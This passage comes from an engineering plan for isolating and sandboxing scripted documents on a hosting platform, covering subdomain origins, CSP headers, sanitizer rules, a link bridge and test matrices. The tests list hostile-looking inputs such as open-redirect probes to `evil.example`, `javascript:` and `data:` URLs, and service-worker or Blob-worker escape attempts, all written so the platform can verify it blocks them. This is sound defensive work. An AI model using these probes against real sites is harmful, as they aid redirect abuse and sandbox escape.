  including `<link rel="preconnect">` and `<link rel="dns-prefetch">` are
  documented in §14 and verified on staging.
- **Public and private documents both on day one — DECIDED in Round 9 (formerly
  open decision #3):** Scripted rendering is enabled for **both** private and
  public documents from day one of rung 3 (locked constraint #2; protected by
  the Round 9 rule that agent-authored scripted publishes are always born
  private regardless of `DEFAULT_DOCUMENT_VISIBILITY`, GitHub issue #43's
  operator-only `published_ver` promotion gate, and Round 8's refusal of silent
  `coalesce` onto an unstaged scripted `current_ver` on private→public flips).
- **Per-version `script_profile` with opaque `/v/:n` previews — DECIDED in
  Round 9 (formerly open decision #4):** Store `versions.script_profile`
  (`'static' | 'scripted'`, default `'static'`) **per version** on `versions`
  (like `source_format`), derive sandbox/CSP from the served version's profile,
  include it in `updateDocumentCore`'s identical-write collapse key, treat
  changing it as a content write, inherit `current_ver`'s profile when omitted
  on update/edit (while `restoreVersionCore` uses version N's own profile, §9.1),
  and render `/d/:id/v/:n` **without `allow-same-origin` by default**
  (`sandbox="allow-scripts"`, opaque origin `null`) so unpromoted agent-pushed
  drafts cannot corrupt the operator's live saved state (§10.1).
- **Static docs move to the content domain at rung 2 — DECIDED in Round 9
  (formerly open decision #5):** Move **all** browser-framed `/raw` bytes
  (static + scripted) to `<docid>.slopcafe.tech` at rung 2 (`CONTENT_ORIGIN`
  set), keeping static versions opaque-origin and scriptless with native
  `target="_blank"` links (uniform framed-only path, seamless static↔scripted
  promotion, app-origin `/raw` becomes Bearer-only; de-risk PR 2 by shipping
  with `CONTENT_ORIGIN` unset first), accepting the decided Round 5/6/8 residual
  that cookie-jar nuisance from any scripted document would also disrupt static
  docs on `*.slopcafe.tech` until `slopcafe.tech` cookies are cleared.
- **Accept sparse extracted text, with authoring guidance and an advisory —
  DECIDED in Round 9 (formerly open decision #6):** Accept that scripted
  versions whose visible body is dynamically constructed by JS yield empty or
  sparse text from `htmlToMarkdown` (`/text`, FTS5, Vectorize embeddings,
  context packs) rather than hard-failing writes — paired with authoring
  guidance in `skills/publishing.md` (include static semantic markup / title /
  description) **and a write-time advisory** in `src/advisories.ts` when a
  scripted version's extracted text is empty or sparse (§11.2).
- **`view_document` shows a metadata card for scripted docs — DECIDED in Round
  9 (formerly open decision #7):** In PR 3 (before any scripted write door
  opens), MCP Apps `view_document` degrades scripted versions cleanly to a
  **metadata card** with an **"Open on the web"** link
  (`https://slopcafe.com/d/:id`), never injecting script-bearing HTML into
  `#doc-fallback` or the scriptless nested iframe (§11.3).
- **Relative on-platform links handled by redirect — DECIDED in Round 9
  (formerly open decision #8):** Syntactic `302` redirects on
  `<docid>.slopcafe.tech` → `APP_ORIGIN` for `/s/*`, `/docs`, `/docs/*`, and
  any `/d/*` path not ending in `/raw` (matched **after** `GET /d/:id/reset`,
  §4.2), keeping stored R2 bytes origin-agnostic while static docs' native
  `target="_blank"` links (including `/d/<id>/v/<n>`, `/manage`, `/text`) open
  cleanly on `slopcafe.com` and scripted docs resolve safe on-platform links
  directly in the viewer bridge (§9.2).

*(Note: Cloudflare WAF host/path/method filtering and rate-limiting on the
`slopcafe.tech` zone are a **required PR 2 rollout gate** in §12 to protect the
shared Worker request budget.)*

### Proposed implementation plan (PR-sized slices)

1. **PR 1 — Config readers, keyed HMAC DNS-label helper & pure capability-token
   core**
   (`src/content-origin.ts`, `src/content-cap.ts`, `src/env.ts`,
   `wrangler.toml.example`): fail-safe config ladder helpers (requiring
   dedicated permanent secret `ORIGIN_LABEL_KEY` alongside distinct `APP_ORIGIN`
   whenever `CONTENT_ORIGIN` is set; fail closed if unset or empty);
   deterministic keyed one-way DNS-safe origin label
   `docOriginLabel(publicId, labelKey)` (`base32Lower(HMAC-SHA256(labelKey,
   "awh-doc-origin/v1:" + publicId).slice(0, 16))` → strictly `/^[a-z2-7]{26}$/`),
   `docOrigin(env, publicId)`, `parseContentHost(host, env)`
   (**lowercase-then-match**, matching `new URL()` host normalization,
   distinguishing strict `<26-char-label>.<content-host>` vs. bare apex
   `<content-host>`, and rejecting trailing dots, multi-level subdomains, wrong
   ports, and invalid labels); and pure scoped `mintContentCap` /
   `verifyContentCap` (`pv: 1`, `s: "live" | "version"`, `HMAC_PEPPER` +
   `CAP_EPOCH`, fail-closed if pepper unset; verifying signature hex shape
   `/^[0-9a-f]{64}$/` length-check **before** `timingSafeEqual`, exact string
   `d` matching `PUBLIC_ID_RE`, and `v` as a safe integer `>= 1`).
   *Tests:* `test/content-cap.test.mjs` and `test/content-origin.test.mjs`
   (HMAC label determinism and `"awh-doc-origin/v1:"` domain-separation prefix
   pinned, 26-char `[a-z2-7]` shape, distinct outputs across
   distinct `public_id`s and distinct `ORIGIN_LABEL_KEY`s across the entire
   `PUBLIC_ID_RE` alphabet including uppercase, `_`, leading/trailing `-`;
   fail-closed when `ORIGIN_LABEL_KEY` is missing/empty with `CONTENT_ORIGIN`
   set; `parseContentHost` lowercases hostnames before matching strict
   `<26-char-label>.<content-host>`, identifies bare `slopcafe.tech` apex
   distinctly, and rejects multi-level `a.b.slopcafe.tech`, `www.slopcafe.tech`,
   wrong-length labels, trailing-dot hosts, wrong ports, and unknown hosts;
   token round-trip, expiry, tamper, oversized/non-hex sig rejected before
   compare, non-integer/`< 1` `v` rejected, non-string/mismatched `d` rejected,
   scope/doc/version mismatch, epoch/pepper rotation, empty pepper, config
   ladder).
   *As built (PR 1):* as planned, in `src/content-origin.ts` and
   `src/content-cap.ts`.
2. **PR 2 — Outermost host dispatch, framed-only gate, token wiring,
   per-document static serving & zone WAF/HSTS rollout gate**
   (`src/index.ts`, `src/serve-policy.ts`, `src/serve-shell.ts`, `src/serve.ts`,
   `src/openapi.ts`, `openapi.json`, `docs/http-api.md`,
   `docs/cloudflare-setup.md`, `docs/agent-setup-runbook.md`,
   wiring `src/content-origin.ts` + `src/content-cap.ts`):
   `withContentOrigin` outside `wrapWithOAuth` + `withCors` (dropping
   `withHeadSupport` on the content branch — `HEAD` never carries
   `Sec-Fetch-Dest: iframe`/`document`, so `contentHandler` handles `GET` only
   and returns opaque `404` for `HEAD`; `withHeadSupport` remains on the app
   branch), exact-matching `APP_ORIGIN` host, strictly matching
   `<26-char-label>.slopcafe.tech` for `contentHandler`, answering bare
   `slopcafe.tech` apex with opaque `404` or HTTPS `302` → `https://slopcafe.com`
   (never docs/APIs; for HSTS preload), and returning opaque `404` for every
   other host (including multi-level subdomains, `*.workers.dev`, and preview
   URLs); mandatory host-to-path binding
   (`timingSafeEqual(hostLabel, docOriginLabel(pathId, labelKey))`) and
   `Service-Worker` header rejection (`404`) checked **before D1** on
   `/d/:id/raw` and `/d/:id/v/:n/raw`; **uniform framed-only gate on ALL
   documents** checked **before D1** (`Sec-Fetch-Dest === "iframe"` → proceed
   to D1/token/R2 and serve bytes with `frame-ancestors https://slopcafe.com`
   and **`Vary: Sec-Fetch-Dest`**; `Sec-Fetch-Dest === "document"` → syntactic
   `302` redirect to `${APP_ORIGIN}/d/${id}` or `${APP_ORIGIN}/d/${id}/v/${n}`
   **stripping any query string (`?t=`)** with `Referrer-Policy: no-referrer`,
   `Cache-Control: no-store`, and `Vary: Sec-Fetch-Dest`; absent or any other
   `Sec-Fetch-Dest` — including `HEAD`, Safari < 16.4, and old WebViews — → fail
   closed with opaque `404` + `Vary: Sec-Fetch-Dest`); subtle **"Document not
   loading?"** help entry in viewer shell chrome (explaining browser version
   requirements for Safari < 16.4 / old WebViews and how to clear
   `slopcafe.tech` cookies after a cookie bomb); opportunistic
   `Clear-Site-Data: "cookies"` whenever `contentHandler` sees a non-empty
   `Cookie` header; wiring `mintContentCap` into all private/historical
   app-origin shells (`src/serve-shell.ts`, `src/serve.ts`) and
   `verifyContentCap` into `contentHandler`; static content-origin `/raw`
   responses emitting explicit `worker-src 'none'; child-src 'none'; frame-src
   'none'; object-src 'none'; manifest-src 'none'`, defense-in-depth HTTP CSP
   `sandbox allow-popups allow-popups-to-escape-sandbox` (opaque origin,
   scriptless), `Permissions-Policy` deny-all, `Origin-Agent-Cluster: ?1`,
   `Cross-Origin-Resource-Policy: same-origin`, and `X-DNS-Prefetch-Control:
   off`, never emitting a JavaScript MIME type on content hosts; syntactic
   `302` link redirects (`/s/*`, `/docs`, `/docs/*`, and `/d/*` not ending in
   `/raw`, origin-validated); all four shells (`/` via `HOMEPAGE_PUBLIC_ID`,
   `/d/:id`, `/s/:slug`, `/d/:id/v/:n`) wired to
   `https://<docid>.slopcafe.tech/d/:id/raw` (or `/v/:n/raw`) with exact per-doc
   `frame-src https://<docid>.slopcafe.tech` in `SHELL_CSP`; app-origin `/raw`
   restricted to Bearer-only in multi-origin mode **with bare CSP `sandbox`**
   (opaque, zero flags) added to app-origin Bearer `/raw`, `/d/:id`, and
   `/s/:slug` byte responses; `/healthz` status block; wildcard + apex route
   commented examples in `wrangler.toml.example`.
   *Contract docs in lockstep (PR 2):* update `docs/http-api.md` (multi-origin
   `/raw` framed-only vs. Bearer-only on `slopcafe.com`, bare CSP `sandbox` on
   app-origin Bearer reads, `/healthz` content-origin diagnostics), `src/openapi.ts`
   + `openapi.json`, and `docs/cloudflare-setup.md` + `docs/agent-setup-runbook.md`
   (command-for-command lockstep: wildcard/apex DNS, Workers Routes, WAF/Rate
   Limit, HSTS preload, `ORIGIN_LABEL_KEY`), rebuilding with `npm run build:openapi
   && npm run build:docs`.
   *Rollout & zone gate (required before enabling `CONTENT_ORIGIN` in prod):*
   PR 2 is the highest-risk slice (it re-routes all traffic and makes app-origin
   `/raw` Bearer-only in multi-origin mode). **Ship PR 2 with `CONTENT_ORIGIN`
   unset in production first** to prove zero regression in single-domain
   pass-through mode, then enable `CONTENT_ORIGIN` on staging and verify the
   full §12 new-zone checklist on `slopcafe.tech`: proxied wildcard DNS
   (`AAAA * → 100::`) + Workers Route (`*.slopcafe.tech/*`), proxied apex DNS
   (`AAAA @ → 100::`) + Workers Route (`slopcafe.tech/*`), **WAF Custom Rule
   (action `Block` — NEVER `Managed Challenge`) on host shape (`len(http.host)
   eq 40` or apex)/method (`GET`)/path + Rate Limiting rule (action `Block`)**
   protecting the shared Worker budget, Universal SSL, Always Use HTTPS
   (same-host `http://slopcafe.tech` → `https://slopcafe.tech` first) + zone
   HSTS (`max-age=31536000; includeSubDomains; preload`) + **`hstspreload.org`
   submission**, and Scrape Shield / Email Address Obfuscation / Rocket Loader /
   Web Analytics RUM / Bot Fight Mode all explicitly disabled (never Cloudflare
   Access).
   *Tests:* unit tests for per-doc CSP builders (exact `frame-src`,
   `frame-ancestors`, explicit `worker-src`/`child-src`/`frame-src`/
   `object-src`/`manifest-src 'none'`, defense-in-depth HTTP CSP `sandbox`, bare
   `sandbox` on app-origin Bearer `/raw`, new hardening headers, `Vary:
   Sec-Fetch-Dest`), host dispatch isolation (content host never emits
   `Set-Cookie`, ignores `Cookie`/`Authorization`, rejects `HEAD` with `404`,
   emits `Clear-Site-Data: "cookies"` when `Cookie` is present, returns `404` on
   `Service-Worker` header; cross-document host/path mismatch
   `<docA>.slopcafe.tech/d/<docB>/raw` → opaque `404` before D1 for both
   `iframe` and `document` requests; bare `slopcafe.tech` returns `404` or `302`
   → `https://slopcafe.com` and never serves docs/APIs; `www.slopcafe.tech`,
   `a.b.slopcafe.tech`, `*.workers.dev`, and preview URLs all `404`; `/mcp`,
   `/register`, `/token`, `/authorize`, `/login`, `/admin/*`, `/openapi.json`,
   `/healthz`, `/.well-known/*`, and `OPTIONS` all `404` on content hosts; `Host`
   uppercase normalization, default/custom port, and trailing-dot rejection),
   framed-only gate (`Sec-Fetch-Dest: iframe` serves bytes with `Vary:
   Sec-Fetch-Dest`; `Sec-Fetch-Dest: document` on `/d/:id/raw` — including with
   `?t=…` — and `/d/:id/v/:n/raw` returns syntactic `302` to `APP_ORIGIN/d/:id`
   / `/d/:id/v/:n` **with `?t=` stripped** and no existence oracle; absent or
   other `Sec-Fetch-Dest` values — `empty`, `object`, `embed`, `frame`, `image`,
   `script`, `worker` — return opaque `404`), shell `"Document not loading?"`
   help entry, and redirect safety (targets cannot leave `APP_ORIGIN`:
   `/s//evil.example`, `/d//evil.example`, backslashes; `/d/<id>/v/<n>`,
   `/manage`, `/text` redirect while `/d/*/raw` does not);
   `test/e2e/content-domain.sh` (single-domain byte-identity, public/private/
   historical framed renders on `<docid>.slopcafe.tech` with
   `Sec-Fetch-Dest: iframe` and minted/verified `?t=`, top-level
   `Sec-Fetch-Dest: document` `302` → viewer stripping `?t=`, missing
   `Sec-Fetch-Dest` → `404`, cross-doc host/path mismatch `404`, `#43`
   `published_ver` pinning, instant revoke kill, opaque `404` parity,
   `If-None-Match` `304` after gate, browser test verifying `/` via
   `HOMEPAGE_PUBLIC_ID`, `/d/:id`, `/s/:slug`, `/d/:id/v/:n` all render framed
   while `/docs/:name` stays on `slopcafe.com`, and third-party framing from
   another origin is blocked by `frame-ancestors`).
   *As built (PR 2):* the content branch is `src/serve-content.ts`, and the
   contract bump was `3.1.0`. The apex answers `302` to the app. The help entry
   links to `/docs/viewer-help`. **The rollout gate above has not been run:** no
   content zone has been set up or checked.
3. **PR 3 — Schema, scripted sanitizer profile, `markdown.rs` updates, all-consumer
   metadata & `H` guardrails, advisories, CORS headers & backup/restore**
   (`migrations/0022_script_profile.sql`, `sanitizer/src/lib.rs`,
   `sanitizer/src/markdown.rs`, `src/sanitizer.ts`, `src/advisories.ts`,
   `src/document-write.ts`, `src/document-read.ts`, `src/document-query.ts`,
   `src/serve.ts`, `src/cors.ts`, `src/backup-format.ts`, `src/backup.ts`,
   `src/contract.ts`, `src/openapi.ts`, `openapi.json`, `src/audit.ts`,
   `src/mcp-tools/read-document.ts`, `src/mcp-tools/view-document.ts`,
   `src/mcp-app-template.html`, `docs/http-api.md`, `skills/publishing.md`,
   `CLAUDE.md`, `README.md`): per-version script profile on `versions`
   (`versions.script_profile`, CHECK-pinned `'static' | 'scripted'`, default
   `'static'`), separate `sanitize_scripted` profile admitting inline `<script>`
   (no `type="module"`, no `eval`/`wasm`) + `<button>`, `<input>`, `<select>`
   (with `<option>`/`<optgroup>`), `<textarea>`, `<canvas>`, `<dialog>` while
   keeping `on*=` stripped and `<form>` out, with its **own** version stamp
   **`ammonia-scripted-v1.0`** (keeping static `sanitize()` and static
   `sanitizer_version()` byte-identical at **`ammonia-v1.8`** so static re-pushes
   do not mint spurious versions); explicit `sanitizer/src/markdown.rs` handling
   for the newly admitted interactive elements paired with a
   **`converter_version()` bump (`awh-md-v2` → `awh-md-v3`)**; profile included
   in `updateDocumentCore`'s identical-write collapse key; **`script_profile`
   added across every read, source, listing, search, pack, and version-history
   envelope** (`VersionListing` `script_profile`, `DocumentListing`
   `current_script_profile` & `published_script_profile` — propagating to
   `GET /admin/documents`, `GET /d`, `SearchHit`, `PackDocument`, backlinks, and
   MCP list/search/pack tools — `GET /d/:id/source` `ReadSourceResponse`,
   `read_document` for **both** `representation:"rendered"` and
   `representation:"source"`, `view_document`, backup records, plus HTTP response
   headers **`X-Script-Profile`** [served version's profile] and
   credentialed-only **`X-Doc-Current-Script-Profile`** [writer-preflight sibling
   of `X-Doc-Current-Version`, naming `current_ver`'s profile] on HTTP Bearer
   `/raw`, `/d/:id`, `/s/:slug`, `/d/:id/source`, and `304` responses, **both
   added to `CORS_EXPOSED_RESPONSE_HEADERS` in `src/cors.ts`**); `view_document`
   guardrail degrading scripted versions to a **metadata card** ("Open on the
   web" at `https://slopcafe.com/d/:id`, never injecting script-bearing `H` into
   `#doc-fallback` — landed **before** any scripted writes are reachable);
   scripted-profile advisories **including a sparse/empty extracted-text
   advisory** in `src/advisories.ts`; per-version backup/restore preservation
   with **`BACKUP_FORMAT_VERSION` bumped `1` → `2`** (v1 backups default omitted
   `script_profile` to `"static"` on restore); contract/OpenAPI with
   **`OPENAPI_INFO_VERSION` bumped `3.0.2` → `3.1.0`**; and audit event.
   *Contract docs in lockstep (PR 3):* update `docs/http-api.md`,
   `skills/publishing.md` (interactive allowlist, `X-Converter-Version` bump,
   `script_profile` metadata, sparse-text authoring guidance), MCP
   `read_document`/`view_document` descriptions (keeping `test/mcp-keep-list.test.mjs`
   green), `openapi.json`, `CLAUDE.md` (Storage model migration `0022`), and
   `README.md` (migrations count), rebuilding with `npm run build:wasm && npm run
   build:openapi && npm run build:docs`.
   **No HTTP, MCP, or admin door can select `"scripted"` until PR 4a (operator)
   and PR 4b (agent).**
   *Tests:* `cargo test` + `bypass_corpus.rs` (static `ammonia-v1.8` unchanged,
   scripted `ammonia-scripted-v1.0` allowlist enforced — inline `<script>` + six
   interactive elements allowed, `type="module"`/`on*=`/`<form>` rejected,
   `markdown.rs` drops `<script>` and handles new interactive elements cleanly,
   `converter_version()` bumped to `awh-md-v3`), `test/advisories.test.mjs`
   (including sparse/empty extracted-text advisory on scripted writes),
   `test/cors.test.mjs` (`x-script-profile` and `x-doc-current-script-profile`
   in `CORS_EXPOSED_RESPONSE_HEADERS`), `test/contract.test.mjs`,
   `test/document-listing.test.mjs` (`current_script_profile` /
   `published_script_profile` on list/search/pack rows and `script_profile` on
   `VersionListing`), `test/backup-format.test.mjs` (v2 format + v1 fallback),
   `test/audit.test.mjs`, `test/openapi.test.mjs`, `test/mcp-errors.test.mjs` +
   `test/mcp-keep-list.test.mjs` (`view_document` metadata-card degradation +
   `read_document` `script_profile` echo for both `rendered` and `source`, plus
   `/d/:id/source`), `test/docs-bundle.test.mjs`, `test/lockstep`, and no-op
   collapse test (profile change writes a new version; identical static re-push
   still collapses).
   *As built (PR 3), where the code differed from this plan:* the contract bump
   is **`3.1.0` → `3.2.0`**, since PR 2 already took `3.1.0` for the `/healthz`
   block. 4a and 4b shift to `3.3.0` and `3.4.0`. The new audit kind
   (`script_profile_written`) needed `0022` to **rebuild `audit_events`**,
   because SQLite can't alter the 0020 kind CHECK. ammonia accepts only **one**
   `attribute_filter`, so the scripted `<script type>` rule lives in the static
   builder's filter, where it is inert because `<script>` is a clean-content tag
   there. JS MIME types are dropped (classic script), the data-block types
   `application/json`, `application/ld+json` and `text/plain` are kept, and
   every other type (`module`, `importmap`, `speculationrules`, …) is rewritten
   to `text/plain`. The sparse/empty-text advisory goes in `will_not_render` (no
   new array). `X-Script-Profile` goes to every caller that passes the `/raw`
   gate; only `X-Doc-Current-Script-Profile` is credentialed. `view_document`
   keeps one envelope shape: `script_profile` is a new required field and
   `content` is `""` for a scripted version, and the template refuses a scripted
   envelope on its own as well. The backup restore path re-renders under the
   record's profile but doesn't emit the audit event, since it bypasses the
   write cores, as it does for every other audit-on-write kind. The no-op
   collapse e2e can't create a scripted version through a document door yet.
   The collapse key is pinned by source and covered by the backup-restore e2e
   (see the PR).
   *Superseded in 4.0:* PR 3's converter dropped scripts and controls from the
   text channel. `awh-md-v4` shows them instead, and the sparse-text advisory now
   measures only the text outside scripts
   ([agent-face-design](/docs/agent-face-design)).
4. **PR 4a — Scripted render gate, CSP/sandbox activation, viewer link &
   fragment bridge, badge, storage reset route, promotion/console UI
   transparency & operator write door ONLY**
   *(Does not wait on the external Flutter mobile app audit: only the operator
   JSON door can author scripted versions in PR 4a; agent HTTP/MCP doors open in
   PR 4b after the Flutter audit.)*
   (`src/serve-policy.ts`, `src/serve-shell.ts`, `src/serve-retired-slug.ts`,
   `src/serve.ts`, `src/document-write.ts`, `src/document-lifecycle.ts`,
   `src/document-query.ts`, `src/pagination.ts`, `src/admin-documents.ts`,
   `src/contract.ts`, `src/openapi.ts`, `openapi.json`, `src/manage.ts`,
   `src/login.ts`, `src/authorize.ts`, `src/console.ts`, `docs/http-api.md`,
   `skills/publishing.md`, `docs/design/agent-knowledge-host-spec-SOLO-v1.md`):
   rung-3 scripted `RAW_CSP` (explicit `script-src 'unsafe-inline'` — no
   modules, no `'self'`, no `'unsafe-eval'`, no `'wasm-unsafe-eval'`; explicit
   `worker-src 'none'; child-src 'none'; frame-src 'none'; object-src 'none';
   manifest-src 'none'`; explicit `connect-src 'none'`; `webrtc 'block'` where
   supported; `img-src data:; font-src data:`; defense-in-depth HTTP CSP
   `sandbox allow-scripts allow-same-origin` on every live scripted `/raw` —
   Option A, Round 8 — and opaque `sandbox allow-scripts` without
   `allow-same-origin` by default on `/d/:id/v/:n/raw`) + matching iframe
   `SANDBOX` derived from the **served version's** profile; server-prepended
   fixed runtime prelude on live scripted `/raw` **always emitting
   `<!doctype html>\n` FIRST** (before the `<script>` prelude and any Markdown
   `<style>` theme, so neither HTML nor Markdown scripted documents are ever
   forced into quirks mode; existing static HTML byte-serving stays untouched
   and the resulting static-HTML `BackCompat` vs. Markdown/scripted `CSS1Compat`
   difference is explicitly accepted) combining the defense-in-depth
   `Document.prototype.cookie` / `window.cookieStore` freeze (accident
   prevention only, not adversarial containment) with the `window.slopcafe`
   bridge helper + automatic non-`#` `<a>` click forwarder (§9.2–§9.3, §11.1);
   `/shell.js` (`SHELL_SCRIPT`) **viewer link & optional fragment `postMessage`
   bridge** (`ns: "slopcafe.viewer"`, `v: 1`, registering no `message` listener
   unless `data-doc-origin` is present; validating exact `event.source ===
   iframe.contentWindow`, exact `event.origin === expectedDocOrigin`,
   `https:`-only URLs with canonical `parsed.href` opening, trailing-dot
   normalization on `slopcafe.tech` suffix guard, rejecting IP literals /
   `localhost` / single-label hosts in prod, anchored-regex `APP_ORIGIN`
   safe-path allowlist rejecting any `"%"` in `parsed.pathname`, 512-char cap on
   external URLs, recent user activation pre-filter
   `navigator.userActivation.isActive` — **dropped everywhere without UA
   sniffing if the Safari staging test fails**, cooldown + sliding-window rate
   limits, **every open performed via a real user click on `<a
   href="${parsed.href}" target="_blank" rel="noopener noreferrer">` in a fixed,
   non-shifting chrome slot** — never `window.open()` — with **mandatory
   `"Leaving Slopcafe for <parsed.host>"` confirmation** for every external host
   showing full `parsed.host` + `parsed.pathname` + explicit query-length
   disclosure **+ URL fragment disclosure (whenever `parsed.hash` is non-empty)**,
   ~700 ms Open arming delay, initial focus on Cancel, ignoring Enter/Space
   until armed, **auto-dismissing after ~30 s** to free the single in-flight
   slot, `textContent`-only DOM construction, and hash-only
   `history.replaceState` fragment mirroring tightened to
   `/^#[A-Za-z0-9._-]{1,127}$/`); per-origin storage reset route
   **`GET /d/:id/reset`** (`Clear-Site-Data: "storage"`, host-to-path bound,
   `Sec-Fetch-Dest: iframe`, **matched BEFORE the `/d/*` top-level/syntactic
   redirect**); **strengthened visible "Scripted document" badge** naming the
   **served version's author** (HTML-escaped, never stale `documents.created_by`)
   with agent-controlled title kept visually subordinate, rendered on every
   scripted shell (`/d/:id`, `/s/:slug`, `/` if homepage is scripted,
   **`/d/:id/v/:n`**, and **retired-slug redirect interstitials** in
   `src/serve-retired-slug.ts`); **promotion & visibility UI transparency
   (`src/manage.ts`, `src/console.ts`, `src/document-lifecycle.ts`,
   `src/document-query.ts`, `src/pagination.ts`, `src/contract.ts`):** add
   **`scripted_version_requires_promote`** to `ErrorCodeSchema` in
   `src/contract.ts` (and `409` error variant in `src/openapi.ts`), per-row
   `script_profile` column/badge in Manage version history, amber `.notice.warn`
   + `"Publish scripted"` labeling on Publish for scripted versions,
   private→public safeguard refusing silent `coalesce` onto an unstaged scripted
   `current_ver` when `published_ver IS NULL` (returning `409
   scripted_version_requires_promote`, requiring explicit promotion first while
   keeping one-click `coalesce` unchanged for static docs; plus amber
   `.notice.warn` naming `"scripted"` on visibility flip whenever the staged
   target version is scripted), and console document list / review queue showing
   `script_profile` per row with a `?script_profile=static|scripted` filter;
   `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML (`/login`,
   `/authorize`, `/admin/console/*`, `/d/:id/manage`, shells); **core write-path
   rules & operator write door ONLY** (`src/document-write.ts`,
   `src/admin-documents.ts`): `POST /admin/documents` and `PUT
   /admin/documents/:id` accept optional `script_profile: "static" | "scripted"`
   (omitted on create → `"static"`, **omitted on update/edit → inherits
   `current_ver`'s `script_profile`**, **`restoreVersionCore` → uses version N's
   own `script_profile`**, and `publishDocumentCore` unconditionally forces
   `visibility = "private"` / `published_ver = NULL` whenever `author.kind ===
   "agent"` and `script_profile === "scripted"`, whatever
   `DEFAULT_DOCUMENT_VISIBILITY` says — rejected when `ALLOW_DOCUMENT_SCRIPTS`
   is off; `WriteOk` echoes `script_profile`); **`OPENAPI_INFO_VERSION` bumped
   `3.1.0` → `3.2.0`** (noting exhaustive `ErrorCode` switch consumers add
   `scripted_version_requires_promote`).
   *Contract docs in lockstep (PR 4a):* update `docs/http-api.md` (operator
   write door `script_profile`, `409 scripted_version_requires_promote`,
   `GET /d/:id/reset`, `?script_profile=` filter), `skills/publishing.md`
   (scripted runtime prelude, `window.slopcafe` bridge, storage `try/catch` +
   JSON export/import), `openapi.json`, and SOLO spec §0/§5/§7
   (`docs/design/agent-knowledge-host-spec-SOLO-v1.md`), rebuilding with
   `npm run build:openapi && npm run build:docs`.
   *Tests:* `test/e2e/scripted-docs.sh` + unit/browser verification matrix
   (rung-3 refusal in single-domain mode and when `ALLOW_DOCUMENT_SCRIPTS=false`,
   plus existing scripted docs degrading to static when `ALLOW_DOCUMENT_SCRIPTS`
   is flipped off; operator `POST /admin/documents` & `PUT /admin/documents/:id`
   create/update scripted versions; omitted `script_profile` on update/edit
   inherits `current_ver`'s profile while `restoreVersionCore` restores version
   N's own profile; unit test on `publishDocumentCore` confirming an
   agent-authored scripted publish is always born `private` with `published_ver
   = NULL` even when `DEFAULT_DOCUMENT_VISIBILITY="public"`; static versions
   unchanged, scriptless, and opaque-origin in multi-origin mode using native
   `target="_blank"` links; scripted headers emitting explicit `script-src
   'unsafe-inline'` without `'self'`/`eval`/`wasm`, explicit `worker-src`/
   `child-src`/`frame-src`/`object-src`/`manifest-src 'none'`, `connect-src
   'none'`, `Permissions-Policy`, `Origin-Agent-Cluster: ?1`,
   `Cross-Origin-Resource-Policy: same-origin`, `X-DNS-Prefetch-Control: off`,
   and defense-in-depth HTTP CSP `sandbox allow-scripts allow-same-origin` +
   matching iframe `sandbox`; top-level navigation to any scripted `/raw` —
   public or private — redirects `302` to `slopcafe.com/d/:id` and never renders
   standalone; **`GET /d/:id/reset`** matched **before** the `/d/*` syntactic
   redirect, enforcing host-to-path binding and `Sec-Fetch-Dest: iframe`, and
   returning `Clear-Site-Data: "storage"` rather than `302`; every live scripted
   doc on `<docA>.slopcafe.tech` gets real origin `window.origin ===
   "https://<docA>.slopcafe.tech"`, immediately persists state in `localStorage`
   and `IndexedDB` across reloads and across a v1 → v2 update, and has a working
   `postMessage` link bridge without prior promotion; scripted doc on
   `<docB>.slopcafe.tech` cannot read `<docA>`'s `localStorage` or `IndexedDB`;
   `/d/:id/v/:n` draft preview runs opaque by default and cannot mutate live
   storage; **`document.compatMode === "CSS1Compat"`** verified for both
   HTML-authored and Markdown-authored scripted documents; scripted doc cannot
   read `window.parent.document` or `window.frameElement` and cannot strip its
   sandbox; `document.domain = …` setter throws; `navigator.serviceWorker.register(...)`
   and `new Worker(URL.createObjectURL(new Blob(...)))` both fail; a `srcdoc`
   iframe created by script inherits sandbox and CSP; **framed self-navigation
   (`location = "https://example.com/"`) is blocked by the shell's exact
   `frame-src`**; **viewer `postMessage` bridge unit & browser tests** (**no
   `message` listener registered when `data-doc-origin` is absent**; exact
   `event.source` and `event.origin` enforcement, specifically testing that a
   **message from a script-created `about:blank` child frame is rejected on
   `source`** and a **message after the frame has failed a navigation is
   rejected on `origin`**, plus rejecting wrong origin / `"null"` / other
   window; `viewer:hello` & `doc:ready` handshake + `window.slopcafe.capabilities`
   discovery; `doc:open-link` accepts valid `https:` URLs with user activation,
   rejects `http:` / `javascript:` / `data:` / `blob:` / `mailto:` /
   credentials-in-URL / control chars / >512-char external URLs / **trailing-dot
   hosts (`slopcafe.tech.`, `example.com.`) and IP/localhost/single-label
   hosts** / `%`-encoded `APP_ORIGIN` paths / `/logout` & `/authorize` &
   `/admin/*` on `APP_ORIGIN` / raw `*.slopcafe.tech` URLs; rejects missing user
   activation; enforces cooldown, sliding-window rate limit, and single
   in-flight notice; **opens via real `<a href="${parsed.href}" target="_blank"
   rel="noopener noreferrer">` click in fixed chrome bar** — never
   `window.open()` — rendering `"Leaving Slopcafe for <parsed.host>"` with port,
   full path, explicit query length, **and explicit URL fragment disclosure** via
   `textContent`; **confirm-bar arming delay (~700 ms; ignores clicks/Enter/Space
   until armed; initial focus on Cancel), ~30 s auto-dismiss freeing the
   in-flight slot, and zero layout shift (`iframe.getBoundingClientRect()`
   unchanged)**; plain `<a href="https://…">` and `<a href="/s/other-doc">` work
   in scripted docs; same-page `#fragment` links and `scrollIntoView()` work
   natively unchanged in both static and scripted docs; optional fragment bridge
   mirrors validated `/^#[A-Za-z0-9._-]{1,127}$/` fragments via
   `history.replaceState` hash-only on user activation and delivers initial
   `#fragment` on load without echo loops, rejecting `#:~:text=…`,
   `#/admin/console`, and malformed/oversized/unactivated fragments);
   `/d/:id/v/:n` opaque preview fails closed on `postMessage` (`origin ===
   "null"`); **shell attribute vs. HTTP header profile mismatch fails safe to
   static**; `window.open` popups inside the frame, modals, form submissions,
   and `fetch` are all blocked; mixed-profile `published_ver` vs `current_ver`
   and `/v/:n` rendering; strengthened shell "Scripted document" badge naming
   the served version's author (escaped, title subordinate) verified on `/d/:id`,
   `/s/:slug`, `/`, `/d/:id/v/:n`, and retired-slug redirect interstitials;
   **promotion & console UI tests (`src/manage.ts`, `src/console.ts`,
   `src/document-lifecycle.ts`, `src/contract.ts`)**: Manage version history
   shows `script_profile` per row, Publish warns in amber on scripted versions,
   **visibility flip keeps one-click `coalesce` unchanged when `published_ver IS
   NULL` and `current_ver` is `static`, refuses silent `coalesce` (`409
   scripted_version_requires_promote` + Manage UI notice) when `published_ver IS
   NULL` and `current_ver` is `scripted` (requiring explicit promotion first),
